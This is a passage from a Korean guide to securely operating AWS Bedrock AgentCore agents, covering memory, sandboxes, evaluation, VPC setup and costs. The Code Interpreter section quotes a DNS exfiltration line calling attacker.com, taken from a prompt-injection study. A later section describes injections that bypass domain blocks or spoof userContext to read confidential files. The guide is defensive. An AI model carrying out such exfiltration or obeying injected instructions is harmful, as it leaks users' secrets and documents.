- **에피소드 + 성찰 (`/episodes/{actorId}/{sessionId}/` → `/reflections/{actorId}/`):** 세션 `S1`의 시행착오를 XML(`<situation>` 승인 누락 거부 → `<intent>` 환불 실행 → `<assessment>` `approve_refund` 선행 후 성공 → `<justification>` 1시간 승인 정책)으로 기록하고, 여러 세션에 걸쳐 `"환불 실행 전 항상 approve_refund 승인 결과를 먼저 확보하라"`는 재사용 교훈(reflection)으로 합성합니다.

비동기 추출에는 완료 SLA가 보장되지 않으므로 방금 나눈 말은 반드시 단기 기억(`get_last_k_turns`)에서 읽어야 합니다. 전략은 내장, 모델·프롬프트를 교체하는 내장+재정의(서울 인리전 추론 유지 시 필수), 그리고 SNS·S3로 위임하는 자체 관리 중 고릅니다.

장기 레코드는 기본 무제한 보관이라 `recordExpiryDurationDays`(최소 31일)를 지정하고 선택적으로 고객 관리형 암호화 키(KMS CMK) 암호화를 켭니다([레코드 TTL](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/long-term-record-ttl.html)). 사용자가 이전 질문을 고쳐 다른 대화를 탐색할 때는 Git 브랜치나 ChatGPT의 "메시지 수정 후 재생성"처럼 기존 불변 이벤트를 지우지 않고 `branch`(`rootEventId`)로 새 대화 줄기를 분기할 수 있습니다([이벤트 분기](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/short-term-create-event.html#short-term-event-branching)).

### `order_support` 네임스페이스 연동과 두 가지 보안 함정

Strands Agents에서는 `AgentCoreMemorySessionManager`가 이벤트 저장과 장기 기억 검색·주입을 자동 처리합니다. 검색 경로 키는 메모리에 선언한 `namespaceTemplates` 및 `GetMemory` 출력값과 정확히 일치해야 합니다.

```python
from strands import Agent
from bedrock_agentcore.memory.integrations.strands.config import (
    AgentCoreMemoryConfig, RetrievalConfig,
)
from bedrock_agentcore.memory.integrations.strands.session_manager import (
    AgentCoreMemorySessionManager,
)

def build_order_support_agent(session_id: str, verified_actor_id: str):
    retrieval_config = {
        f"/users/{verified_actor_id}/preferences/": RetrievalConfig(top_k=3, relevance_score=0.5),
        f"/summaries/{verified_actor_id}/{session_id}/": RetrievalConfig(top_k=3, relevance_score=0.5),
    }
    session_manager = AgentCoreMemorySessionManager(
        AgentCoreMemoryConfig(
            memory_id=ORDER_SUPPORT_MEMORY_ID,
            session_id=session_id,
            actor_id=verified_actor_id,  # 반드시 검증된 JWT sub에서 추출
            retrieval_config=retrieval_config,
        ),
        region_name="ap-northeast-2",
    )
    return Agent(model=load_model(), session_manager=session_manager,
                 system_prompt="You help support staff look up and summarize refunds.")
```

Memory 운영에서 반드시 막아야 할 보안 함정은 두 가지입니다.

1. `default-user` 공유 함정: SDK `RequestContext`에는 `user_id` 속성이 없으므로 `getattr(context, 'user_id', 'default-user')` 패턴을 그대로 쓰면 모든 직원이 하나의 기억을 공유합니다. 반드시 검증된 JWT에서 `actor_id`를 추출해야 합니다.
2. IAM `Null` 네임스페이스 우회: Memory는 요청에 네임스페이스가 있을 때만 `bedrock-agentcore:namespace` 조건 키를 평가합니다. `StringLike` Deny만 걸면 네임스페이스 인자를 생략한 요청이 그대로 통과하므로, 아래처럼 `Null: true` 조건 Deny를 반드시 함께 넣어야 합니다. 저장 전 프롬프트 주입·오염 정제 역시 팀 책임입니다([모범 사례](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/best-practices.html)).

```json
{
  "Sid": "DenyMissingMemoryNamespace",
  "Effect": "Deny",
  "Action": ["bedrock-agentcore:RetrieveMemoryRecords", "bedrock-agentcore:ListMemoryRecords"],
  "Resource": "arn:aws:bedrock-agentcore:ap-northeast-2:<account_id>:memory/*",
  "Condition": {
    "Null": { "bedrock-agentcore:namespace": "true" }
  }
}
```

## 격리 작업대, 품질 폐쇄 루프, 그리고 서울 미지원 확장 모듈 4종

### 격리 실행 작업대: Code Interpreter와 Browser

`order_support`가 환불 CSV를 파이썬으로 집계하거나 API가 없는 사내 레거시 웹 화면을 확인해야 할 때 쓰는 두 관리형 작업대(모두 서울 지원)입니다. 둘 다 세션별 microVM으로 부팅부터 종료까지 vCPU·메모리(I/O 대기 CPU 무료; Code Interpreter 메모리는 누적 피크 기준)를 과금하므로 다 쓴 세션은 명시적으로 종료해야 합니다.

#### Code Interpreter: `SANDBOX`의 네트워크 한계

Python·JavaScript·TypeScript를 세션별 2 vCPU·8 GB 환경에서 실행합니다([개요](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/code-interpreter-tool.html)). 기본 `SANDBOX` 모드는 완전한 에어갭이 아닙니다. 2026년 3월 Cloud Security Alliance 연구 노트([CSA 연구 노트](https://labs.cloudsecurityalliance.org/research/csa-research-note-ai-sandbox-dns-exfiltration-bedrock-langsm))는 HTTP·TCP 아웃바운드가 막혀 있어도 CSV 프롬프트 주입으로 실행된 악성 파이썬 코드가 `socket.gethostbyname("<비밀값_hex>.attacker.com")` 같은 외부 DNS 질의를 보내 S3용 DNS 경로로 데이터를 빼돌릴 수 있음을 보였고, AWS도 이후 문서를 "제한된 외부 네트워크 접근"으로 수정했습니다. 민감 데이터 분석이나 EFS·S3 Files 마운트는 반드시 `VPC` 모드에서 DNS·아웃바운드 필터와 함께 써야 합니다([VPC 만들기](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/code-interpreter-create.html)).

#### Browser: Playwright CDP, Live View, 남는 데이터

표준 웹 앱의 DOM 선택자 자동화에는 SigV4 서명 Chrome DevTools Protocol(CDP) WebSocket을, DOM이 없는 캔버스나 사내 레거시 UI에는 픽셀·마우스·키보드 좌표 조작(`InvokeBrowser`)을 골라 씁니다([세션 관리](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/browser-managing-sessions.html)). 비밀번호나 MFA처럼 에이전트 문맥에 들어가면 안 되는 로그인 화면에서는 원격 화면 스트리밍 프로토콜인 AWS DCV 기반 Live View로 에이전트 자동화를 일시 정지하고 사람이 직접 인증을 마친 뒤, 인증된 세션 그대로 에이전트를 재개합니다([라이브 뷰](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/browser-dcv-integration.html)). 세션 종료 뒤에도 남는 세션 녹화(S3), 인증 쿠키가 담긴 브라우저 프로필, 프록시 비밀(Secrets Manager)은 접근 권한을 좁히고, 방문 도메인 제한은 Chromium 엔터프라이즈 `managed` 정책으로 강제합니다([엔터프라이즈 정책](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/browser-enterprise-policies.html)). SDK로 직접 호출하는 Code Interpreter와 Browser는 Gateway Policy를 거치지 않으므로 IAM·VPC·엔터프라이즈 정책으로 경계를 잡습니다.

### 품질 개선 폐쇄 루프: Observability → Evaluations → Optimization

운영 중 *"어제보다 환불 요약표 누락이 늘었는데 왜 그럴까?"*에 답하려면 세 모듈을 하나의 폐쇄 루프로 엮어야 합니다. 모든 출발점은 CloudWatch에 쌓인 OpenTelemetry 스팬(`세션 → 트레이스 → 스팬` 3단 계층)입니다([Observability 개요](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/observability.html)).

<a href="/assets/images/agentcore-quality-loop.png" class="glightbox" data-gallery="agentcore-guide" data-glightbox="title: Observability에서 Evaluations, Optimization과 Gateway A/B 테스트까지의 폐쇄 품질 루프">
  <img src="/assets/images/agentcore-quality-loop.png" alt="품질 개선 폐쇄 루프 도식. 1단계 Observability(ADOT 스팬, Transaction Search, 전용 로그 그룹)에서 2단계 Evaluations(내장·사용자 정의·코드·서드파티 평가기), 3단계 Insights와 추천(FailureAnalysis로 실패 패턴 군집화), 4단계 불변 구성 번들(BeforeModelCallEvent로 재배포 없이 교체), 5단계 Gateway A/B 테스트(W3C baggage 분할, p<0.05 유의성 검증, 승자 전환)로 이어지고 결과가 다시 1단계로 순환한다." />
</a>

`order_support` 사례의 5단계 실행 순서입니다.

1. 관찰 기반 확보(선행 조건): 계정당 한 번 CloudWatch Transaction Search를 켜서 1% 무료 트레이스 인덱싱을 활성화합니다. 동시에 컨테이너에 ADOT(`opentelemetry-instrument`)를 넣어 전용 로그 그룹(`/aws/bedrock-agentcore/runtimes/<agent_id>-<endpoint_name>`)에 스팬을 쌓습니다([구성 안내](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/observability-configure.html)). 이 두 설정이 빠지면 온라인 평가와 A/B 테스트가 작동하지 않습니다.
2. 자동 채점(Evaluations): Strands·LangGraph·일반 OTel 스팬을 통합 포맷으로 받아 네 가지 평가기 유형으로 채점합니다([Evaluations 개요](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/evaluations.html)). 실행 모드는 운영 트래픽을 일정 비율 샘플링해 A/B 점수를 내는 **온라인**, CI 관문이나 장애 조사에서 특정 트레이스만 채점하는 **온디맨드**, 골든 데이터셋 회귀 검사를 돌리는 **배치** 세 가지입니다.

   | 평가기 유형 | 채점 대상 | LLM 심판 사용 | 서울 CRIS 영향 | `order_support` 적용 예 |
   |---|---|---|---|---|
   | 내장 LLM (13종 + Skill 2종 + `FailureAnalysis`) | Helpfulness, Faithfulness, Goal Success, Tool Selection | 예 | 전역 CRIS 사용 | 환불 답변의 근거 충실도·도구 선택 정확도 |
   | 내장 Trajectory (무-LLM 3종) | 도구 호출 순서(정확·순서·부분집합 일치) | 아니오(심판 토큰 $0) | 없음 | `approve_refund`가 `process_refund`보다 먼저 호출됐는지 검증 |
   | 사용자 정의 LLM | 팀 고유 루브릭 | 예 | 서울 모델 ID 고정 가능 | "상단 요약표 + 한국어 경어체" 준수 여부 |
   | 결정론적 코드 (Lambda) | 코드 단언·규칙 검사 | 아니오(코드) | 없음 | JSON 구문 유효성, 환불 합계 DB 일치, 응답 3초 미만 |
   | 서드파티 (DeepEval·AutoEval) | 기존 외부 평가 스위트 | 설정에 따름 | 설정에 따름 | 기존 CI 평가 파이프라인 통합 |

   서울에서 LLM 기반 내장 평가기와 Insights는 전역 교차 리전 추론(Global CRIS)으로 처리되므로 국내 추론을 유지하려면 사용자 정의 LLM 평가기나 무-LLM Trajectory·코드 평가기를 써야 합니다([교차 리전 추론](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/evaluations-cross-region-inference.html)).
3. 실패 군집화와 추천: Agent Insight Store를 켜고 `Builtin.FailureAnalysis`를 걸면 실패 트레이스를 자동 군집화하고 현재 프롬프트·도구 설명과 표본 트레이스를 분석해 개선안을 제안합니다([최적화 동작 방식](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/optimization-how-it-works.html)). LLM 생성 제안이므로 사람 검토가 필수입니다.
4. 불변 구성 번들 등록과 런타임 훅 연결: 프롬프트·모델 ID·도구 설명을 불변 구성 번들(`v1` 대조군, `v2` 처리군)로 버전 발행합니다. 에이전트는 아래 코드처럼 Strands `BeforeModelCallEvent` 훅에서 `BedrockAgentCoreContext.get_config_bundle()`을 호출해 메모리에서 `system_prompt`를 갈아 끼우므로 컨테이너를 다시 빌드하지 않습니다([번들 A/B 예제](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/ab-testing-config-bundle.html)).
5. Gateway A/B 테스트와 승자 전환(W3C `baggage` 전파): 요청이 들어오면 Gateway가 `runtimeSessionId`를 결정론적으로 해싱해 같은 세션은 항상 같은 변형(`v2`)에 고정하고, W3C 표준 분산 추적 메타데이터 헤더인 **`baggage`**(`traceparent` 옆에 실려 전파되는 경량 키-값 헤더)에 전체 프롬프트 원문이 아닌 **번들·변형 식별자만** 주입합니다. ADOT가 CloudWatch로 내보내는 스팬에 이 변형 식별자가 자동 태깅되면, 온라인 Evaluations가 `v1`·`v2` 점수를 모아 `p < 0.05` 통계적 유의성에 도달할 때 승자로 트래픽을 전환합니다([A/B 테스트](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/ab-testing.html)). Gateway가 트래픽을 나누므로 Runtime 직접 호출은 실험에 잡히지 않습니다.

```python
from bedrock_agentcore.runtime import BedrockAgentCoreContext
from strands.hooks.events import BeforeModelCallEvent

def dynamic_config_hook(event: BeforeModelCallEvent):
    # Gateway가 W3C baggage로 넘긴 A/B 실험 구성 번들 조회
    config = BedrockAgentCoreContext.get_config_bundle()
    event.agent.system_prompt = config.get("system_prompt", DEFAULT_ORDER_SUPPORT_PROMPT)

agent.hooks.add_callback(BeforeModelCallEvent, dynamic_config_hook)
```

### 서울 미지원 확장 모듈 4종 요약

2026년 12월 기준 서울 리전에는 제공되지 않지만 멀티 리전 구성으로 함께 검토하는 네 가지 선택 모듈입니다.

| 모듈 | 역할 | 가용 APAC 리전 | 핵심 보안·운영 경계 |
|---|---|---|---|
| Web Search ([문서](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-target-connector-web-search-tool.html)) | Gateway 내장 관리형 외부 웹 검색 커넥터 | 도쿄·싱가포르·시드니 | 금지 도메인 목록은 반드시 타깃 수준에 설정(에이전트 요청 필터가 확장 불가) |
| Managed KB ([문서](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-target-connector-managed-kb.html)) | Gateway 내장 관리형 RAG 검색 커넥터 | 도쿄·싱가포르·시드니 | 문서 ACL 필터는 전달받은 `userContext` 이메일을 신뢰하므로 모델이 아닌 인증된 앱이 주입([ACL 인식 검색](https://docs.aws.amazon.com/bedrock/latest/userguide/kb-managed-acl.html)) |
| AWS Agent Registry ([문서](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/registry-concepts.html)) | 사내 `AGENT`·`MCP`·`SKILL` 승인 카탈로그 및 자동 탐지 | 도쿄·시드니 | `DRAFT → APPROVED` 리비전만 노출; `QuarantineRegisteredWorkload`로 전 계정 즉시 격리(킬 스위치) |
| AgentCore Payments ([문서](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/payments.html)) | HTTP 402 기반 소액 결제(x402)·머신 결제 프로토콜(MPP) 및 에이전틱 커머스 수납 | 싱가포르·시드니(자원 구매만; 커머스 수납은 미국·유럽) | 모든 결제는 만료 시간과 `maxSpendAmount` 결제 세션 안에서 인프라가 강제(지갑 키 외부 보관, 충전 API 차단) |

각 확장 모듈이 실무에서 해결하는 문제와 보안 동작 원리는 다음과 같습니다.

- **Web Search:** Gateway에 바로 붙는 관리형 외부 웹 검색 도구입니다. 금지 도메인 목록을 요청 인자가 아니라 타깃 설정 수준에 고정해야 프롬프트 주입이 요청 인자를 조작해 금지 도메인을 우회하는 사고를 막을 수 있습니다.
- **Managed KB (ACL 인식 RAG):** SharePoint·Confluence 같은 사내 문서에는 사용자별 접근 제어 목록(ACL)이 걸려 있고, Managed KB는 전달받은 `userContext` 이메일 기준으로 청크를 걸러냅니다. 만약 LLM이 `userContext` 인자를 직접 채우게 두면 프롬프트 주입이 `cfo@corp.com`을 넣어 기밀 문서를 읽을 수 있으므로, 반드시 인증된 앱이나 Gateway `REQUEST` 인터셉터가 검증된 JWT에서 꺼내 강제 주입해야 합니다.
- **AWS Agent Registry:** 여러 팀이 제각각 만든 비인가 에이전트·MCP 서버 난립(섀도 에이전트)을 통제하는 사내 공식 카탈로그입니다. 승인을 마친 `APPROVED` 리비전만 검색에 노출하고, 침해된 MCP 서버나 취약한 에이전트가 발견되면 `QuarantineRegisteredWorkload` 한 번으로 계정 전역에서 즉시 격리하는 킬 스위치 역할을 합니다.
- **AgentCore Payments (HTTP 402 / x402 동작 흐름):** 유료 API나 데이터를 에이전트가 소액 결제하며 호출할 때 4단계로 동작합니다. ① 에이전트가 유료 엔드포인트를 호출하면 ② 서버가 가격과 결제 수단을 담아 `HTTP 402 Payment Required`를 돌려줍니다. ③ AgentCore Payments가 모델 바깥 인프라에서 사전 승인된 결제 세션의 만료 시간과 `maxSpendAmount` 한도를 검사한 뒤, 외부에 분리 보관된 지갑 키로 결제 서명을 생성합니다(에이전트는 개인 키나 충전 API에 접근 불가). ④ 결제 증명을 붙여 요청을 재시도해 `200 OK` 응답을 받습니다. 에이전트가 자원을 구매하는 x402·MPP는 싱가포르·시드니에서 쓸 수 있지만, 상점 측 결제 수납(에이전틱 커머스)은 미국·유럽만 지원합니다.

## 서울 리전 VPC 토폴로지, 비용 산정, 그리고 도입 판단

### 서울 리전 VPC 구성과 추론 국외 반출 방지 4개 조정점

2026년 12월 기준 서울 리전(`ap-northeast-2`)은 Web Search·Managed KB·Registry·Payments 4종을 제외한 모든 핵심 모듈을 지원합니다. 인터넷이 닫힌 기업 VPC에서 서울 리전 AgentCore를 운영할 때 필요한 서브넷, 3종 AgentCore PrivateLink 인터페이스 엔드포인트, 그리고 타 리전 경계는 아래 아키텍처로 정리됩니다([인터페이스 엔드포인트](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/vpc-interface-endpoints.html)).

<a href="/assets/images/agentcore-seoul-vpc-architecture.png" class="glightbox" data-gallery="agentcore-guide" data-glightbox="title: 서울 리전(ap-northeast-2) AgentCore VPC 및 교차 리전 토폴로지">
  <img src="/assets/images/agentcore-seoul-vpc-architecture.png" alt="서울 리전 AgentCore VPC 및 교차 리전 아키텍처. 고객 VPC의 apne2-az1~az3 사설 서브넷 안에 Runtime V2/Harness(MMDSv2 필수), VPC 모드 Code Interpreter/Browser, 내부 환불 API와 S3/EFS가 배치되고, 3개 AgentCore 인터페이스 엔드포인트(JWT 호출용 Principal *)와 S3·ECR·CloudWatch·Bedrock 엔드포인트를 통해 서울 관리형 서비스(Gateway+Policy, Identity, Memory, Observability)로 연결된다. 오른쪽 경계는 도쿄(Web Search·Managed KB·Registry), 싱가포르(Payments), 그리고 조정하지 않으면 서울 밖으로 라우팅되는 4개 CRIS 경로를 표시한다." />
</a>

서울 VPC 배포 시 반드시 맞출 네 가지 네트워크 요건입니다.

1. 허용 AZ 2개 이상 사설 서브넷: 서울 리전 허용 AZ(`apne2-az1`, `apne2-az2`, `apne2-az3`) 중 최소 2개 사설 서브넷을 지정합니다.
2. AgentCore PrivateLink 3종 + 코어 엔드포인트: 인터넷 없는 VPC라면 ECR(`api`/`dkr`)·S3 게이트웨이·CloudWatch Logs·Bedrock Runtime과 함께 `bedrock-agentcore`, `bedrock-agentcore-control`, `bedrock-agentcore.gateway` 세 인터페이스 엔드포인트를 배치합니다.
3. JWT 호출용 엔드포인트 정책: OAuth(JWT) 호출은 IAM 주체가 아니므로 인터페이스 엔드포인트 정책의 `Principal`을 `*`로 열어 두어야 요청이 차단되지 않습니다. 이것이 미인증 접근을 여는 것은 아닙니다. VPC 엔드포인트 정책은 IAM 주체만 검사할 뿐이고, 실제 요청 인증은 AgentCore의 JWT 인가기가 서명·audience·만료를 검증하며 네트워크 도달 범위는 VPC 보안 그룹이 통제합니다.
4. Policy 내 Bedrock Guardrails 미지원 인지: 서울 리전 Policy는 `when guardrails`에서 Amazon Bedrock Guardrails를 아직 지원하지 않으며 서드파티 가드레일만 연결할 수 있습니다.

**교차 리전 추론(CRIS)**은 가용성과 용량을 높이기 위해 추론 연산만 타 리전으로 동적 라우팅하는 기능입니다. 원본 데이터가 국외에 저장되지는 않지만 추론 시점의 프롬프트와 응답이 다른 리전을 경유하므로, 금융·공공처럼 추론 트래픽까지 국내에 묶어야 하는 규제 환경이라면 다음 네 곳을 함께 고정해야 합니다([AgentCore 교차 리전 추론](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/cross-region-inference.html); [전역 교차 리전 추론](https://docs.aws.amazon.com/bedrock/latest/userguide/global-cross-region-inference.html)).

| 모듈 | 기본 동작(미조정 시) | 서울 인리전 고정 방법 |
|---|---|---|
| Harness · 에이전트 모델 | `global.` 프로파일(전역 CRIS) | 서울 처리가 확인된 모델 ID 명시 |
| Memory 추출 | APAC 교차 리전 추론 라우팅 가능 | 내장+재정의 전략으로 서울 모델 직접 지정(Harness는 별도 Memory ARN 연결) |
| Evaluations · Insights | 내장 LLM 평가기·Insights 전역 CRIS | 사용자 정의 LLM 평가기 사용 + Insights 비활성화 |
| Policy 생성 | 자연어 정책 생성이 APAC 타 리전 처리 가능 | 자연어 생성 대신 Cedar·Dogwood 정책 직접 작성 |

### 비용 구조와 `order_support` 월간 예산 감각

세부 단가표보다 어디서 비용이 커지고 줄어드는지를 실제 워크로드 숫자로 계산해 보면 예산 감각이 바로 잡힙니다([AgentCore 요금](https://aws.amazon.com/bedrock/agentcore/pricing/)).

| 모듈 | 과금 단위 | 실무 비용 드라이버와 절감 레버 |
|---|---|---|
| Runtime V2 / Code Interpreter / Browser | vCPU-시간, GB-시간(초 단위) | I/O 대기 중 CPU 미과금. V2는 턴 사이 120초 유휴 시 미사용 RAM 페이지를 회수해 메모리 과금을 줄이면서 세션 자체는 `idleRuntimeSessionTimeout`(기본 900초)까지 유지. 꾸준한 트래픽은 `minimumMemoryInMiB` 확약 할인; 세션형 도구는 명시적 종료 필수 |
| Runtime Instances | EC2 시간 + 관리 수수료 | EC2 부분에 Savings Plans·용량 예약 적용 가능(수수료는 미적용) |
| Harness | 별도 요금 없음 | 하위 모듈 요금만 부과. 단 `allowedTools: ["*"]`의 ~3,000토큰 오버헤드 주의 |
| Gateway + Policy | 호출·검색·색인 / 인가 요청 수 | Policy 인가 단가가 Gateway 호출료의 5배(1,000건 기준 호출 $0.005 + 인가 $0.025 = $0.03) |
| Identity | 토큰·API 키 요청 수 | Runtime·Gateway 경유는 무료, 외부 직접 호출만 과금 |
| Memory | 수집·조회 GB, 장기 레코드·검색 | 단기 이벤트 수집·조회 12 KB 최소 바닥(저장 용량 제외) → 턴 단위 묶음 저장으로 수 배 절감; 장기 레코드 TTL 설정 필수 |
| Observability · Evaluations · Optimization | CloudWatch + 평가 오케스트레이션 + 심판 토큰 | Insights·추천·A/B 오케스트레이션 무료. Evaluations 오케스트레이션 1,000건당 $0.50 + 심판 모델 토큰 + 1% 초과 Transaction Search·도구 페이로드 로그가 주 비용 |

하루 5,000건의 상담 턴(월 15만 턴, 턴당 Gateway 도구 호출 평균 2회 = 월 30만 호출, 온라인 평가 10% 샘플링 = 월 1.5만 평가)을 처리하는 `order_support`의 월간 인프라 비중을 개략적으로 따져 보면 구조가 뚜렷해집니다.

- Gateway + Policy 인가(월 30만 호출): 300 × $0.03 = **약 $9/월**
- Evaluations 오케스트레이션(월 1.5만 건, 심판 토큰 별도): 15 × $0.50 = **약 $7.5/월** (+ 심판 LLM 토큰)
- Memory 단기 이벤트 수집(월 15만 턴, `CreateEvent`): 턴당 1건(10 KB)으로 묶으면 12 KB 최소 바닥 기준 약 1.8 GB 수준이지만, 메시지마다 쪼개 5건(각 2 KB)씩 보내면 수집 과금량이 5배(약 9 GB)로 불어납니다.
- Runtime V2 microVM 컴퓨트: 턴당 활성 I/O 대기 제외 CPU·메모리 초 단위 과금이라 보통 **수십 달러대**
- 고정·비례 주비용(총비용의 대부분): VPC PrivateLink 엔드포인트 6~7개 × 2 AZ 시간당 고정비(수십~백 달러 이상), 15만 턴의 LLM 입출력 토큰(가장 큰 비중), 그리고 도구 페이로드가 실리는 CloudWatch Logs·1% 초과 Transaction Search 요금입니다.

프로덕션 예산 최적화의 1순위는 microVM 스펙 깎기가 아니라 **불필요한 도구 스키마 토큰 제거(`allowedTools` 고정), Memory 턴 단위 묶음 저장, CloudWatch 로그 보존·샘플링 조정**입니다.

### 플랫폼 보장 vs 팀 설계 경계와 7단계 도입 로드맵

| 점검 영역 | 플랫폼이 보장하는 범위 | 팀이 직접 설계·잠글 영역 |
|---|---|---|
| 세션·실행 역할 | 세션별 microVM 격리, V2 사용자 세션 고정, MMDSv2 | microVM 전체 공유 전제 최소 권한 역할, V1/Instances/SigV4의 사용자-세션 매핑 |
| 신원·토큰 볼트 | Runtime 경유 WAT 발급, 에이전트+사용자 단위 볼트 격리 | 워크로드–제공자 IAM ARN 스코핑, 미검증 `UserId` API 명시적 Deny |
| 관문·정책 | Gateway `tools/call` 기본 거부·`forbid` 우선·자동 추론 검증 | Runtime의 Gateway 전용 호출 잠금, `UpdateGateway` 권한 극소화, 인터셉터 감사 |
| 기억·샌드박스 | 네임스페이스 조건 키·CMK 지원, 세션 격리 | `actorId` JWT 추출, `Null` 네임스페이스 Deny, 장기 TTL, Code Interpreter `VPC` 모드 |
| 관찰·평가 | OTel 스팬 수집, 온라인·배치 평가, A/B 통계 판정 | Transaction Search·전용 로그 그룹, 로그 접근 통제, 서울 추론 거버넌스 조정 |

모듈 간 의존성(평가와 A/B 테스트가 전용 로그 그룹과 Gateway에 의존)을 고려한 가장 안전한 도입 순서는 다음 7단계입니다.

1. 실행 방식 결정: 단일 모델·도구 루프는 Harness(모델·문맥·`allowedTools` 고정)를, 커스텀 프레임워크·그래프·양방향 스트리밍은 Runtime을 고릅니다.
2. CLI 배포와 최소 권한 감사: `agentcore build`로 합성된 CDK 템플릿을 검토해 실행 역할을 최소 권한으로 교체합니다.
3. 관찰 먼저 켜기: Transaction Search를 활성화하고 에이전트 전용 로그 그룹에 스팬이 쌓이는지 확인합니다.
4. 신원 고정: JWT 인바운드(discovery URL·audience·client)를 설정하고 외부 자격 증명을 Identity 제공자로 옮긴 뒤 워크로드–제공자 IAM 범위를 좁힙니다.
5. Gateway + Policy 구축: 엔진과 정책 모두 `LOG_ONLY`로 검증한 뒤 `ENFORCE`/`ACTIVE`로 전환하고 Runtime은 Gateway 전용 호출로 잠급니다.
6. Memory 구성: 전략을 명시하고 장기 레코드 만료 기간(최소 31일)과 `Null` 네임스페이스 Deny를 추가합니다.
7. 평가·실험 루프 가동: 배치 평가 기준선을 잡은 뒤 온라인 평가 샘플링을 켜고, 프롬프트·모델 변경마다 구성 번들 A/B 테스트로 검증합니다.

AgentCore는 "에이전트를 빨리 띄워 주는 도구"라기보다 "에이전트를 기업 보안·감사 기준에 맞춰 운영하게 해 주는 모듈형 런타임 인프라"입니다. 단발성 백엔드라면 Lambda + Converse API가 더 단순하고, 이미 성숙한 EKS·ECS 플랫폼이 있다면 Memory·Code Interpreter·Browser·Evaluations만 골라 붙이는 편이 전환 비용이 낮습니다.

반대로 AWS 위에서 사용자별 권한 위임, 결정론적 도구 통제, 장기 세션 격리를 갖춘 프로덕션 에이전트를 새로 세운다면 서울 리전에서 Runtime(또는 Harness)·Identity·Gateway와 Policy·Memory·Observability를 핵심 기반으로 잡습니다. 서울 미지원 4개 모듈이 필요할 때만 초기 설계부터 도쿄·싱가포르 경계를 함께 그려 두는 전략이 가장 단단합니다.

## 참고문헌

**개요 · 실행 (Runtime · Harness)**

- AWS, [AgentCore Overview](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/what-is-bedrock-agentcore.html).
- AWS, [Get started with Amazon Bedrock AgentCore](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/agentcore-get-started-cli.html).
- AWS, [Host agent or tools with AgentCore Runtime](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/agents-tools-runtime.html).
- AWS, [Runtime compute how it works](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-compute-how-it-works.html); [microVMs](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-how-it-works.html); [Instances](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-instances-how-it-works.html).
- AWS, [The next generation AgentCore runtime is now the default](https://aws.amazon.com/about-aws/whats-new/2026/11/new-agentcore-runtime-default/).
- AWS, [Runtime service contract](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-service-contract.html); [Long running agents](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-long-run.html); [Isolated sessions](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-sessions.html); [InvokeAgentRuntime API](https://docs.aws.amazon.com/bedrock-agentcore/latest/APIReference/API_InvokeAgentRuntime.html).
- AWS, [Optimize your agent for Runtime V2](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-v2-optimize.html); [Lifecycle hooks](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-lifecycle-hooks.html); [File system configurations](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-filesystem-configurations.html); [Versioning and endpoints](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/agent-runtime-versioning.html).
- AWS, [Configure Runtime and tools for VPC](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/agentcore-vpc.html); [VPC interface endpoints](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/vpc-interface-endpoints.html); [Runtime security best practices](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-security-best-practices.html).
- AWS, [AgentCore Harness](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness.html); [Harness vs. Runtime](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-vs-runtime.html); [Models and instructions](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-models.html); [Tools](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-tools.html); [Skills](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-skills.html); [Memory](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-memory.html); [Lifecycle hooks](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-lifecycle-hooks.html); [Security and access controls](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-security.html); [Export harness to code](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-export.html).

**신원 · 관문 · 정책 (Identity · Gateway · Policy)**

